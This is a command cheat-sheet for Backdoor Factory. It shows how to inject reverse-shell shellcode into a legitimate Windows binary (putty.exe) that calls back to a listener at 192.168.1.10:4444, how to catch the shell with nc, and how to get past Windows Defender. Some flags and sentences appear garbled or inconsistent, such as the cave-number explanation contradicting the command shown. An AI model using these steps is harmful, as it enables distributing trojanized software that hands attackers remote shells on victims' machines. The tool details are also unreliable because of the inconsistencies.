# Introduction

+ Backdoor Factory patches PE binaries (Windows .exe/.dll) and some ELF binaries to include shellcode.
+ It searches for "code caves" — dead space inside sections — and places the shellcode there with a jumping stub.
+ Options include serially chaining multiple cave injections, or replacing entire sections with hostile code.
+ Popular for turning a legitimate binary into a trojan that runs your payload before/after normal logic.

# Commands

1. **Show executable information and available options for a target binary:**
```bash
$ backdoor-factory -f putty.exe -s
```
+ `-s` prints sections, code caves, and available payload options.

2. **Patch a Windows binary with reverse shellcode in a code cave:**
```bash
$ backdoor-factory -f putty.exe -H 192.168.1.10 -P 4444 -HOrw -c 1 -p 3
```
+ `-c 0` tries the first cave, `-p 3` chooses the reverse TCP shellcode, `-HO` hides output.

3. **Force section-level injection when cave fitting is unreliable:**
```bash
$ backdoor-factory -f putty.exe -s -S
```

4. **Verify the patched file still runs and delivers your payload:**
```bash
$ nc -lvnp 4444 &
$ wine ./putty_backdoored.exe
```

5. **Show all built-in payload types:**
```bash
$ backdoor-factory --show-silent
```

## Options

+ `-f` input binary; `-o` output file (defaults to `flipped.bin`).
+ `-H` set the LHOST for reverse shellcode; `-P` sets the LPORT.
+ `-c` cave number to use (start with `-s` to enumerate caves first).
+ `-p` payload ID; combine with `-H` and `-P` for reverse connections.
+ `-HOrw` and other suffixes pick shellcode wrapper behaviors (hide, run, wait).
+ `-I` inject into an already-running process via `_inject` (needs `-p 5`).

## Notes

+ Authorization: trojining binaries is an offensive action — only on systems you are authorized to test.
+ Kali install: `apt install backdoor-factory`; it pulls Python 3 and PyInstaller deps.
+ Arch: `yay -S backdoor-factory` from the AUR (or clone it from `secretsquirrel` on GitHub).
+ Works best on x86 32-bit PE binaries; large .NET binaries often fail — check with `-s`.
+ Windows Defender easily flags well-known cave stubs; pair with Work in runtime loaders for real use.
+ Always test the patched binary in a sandbox to ensure it still runs normally first.
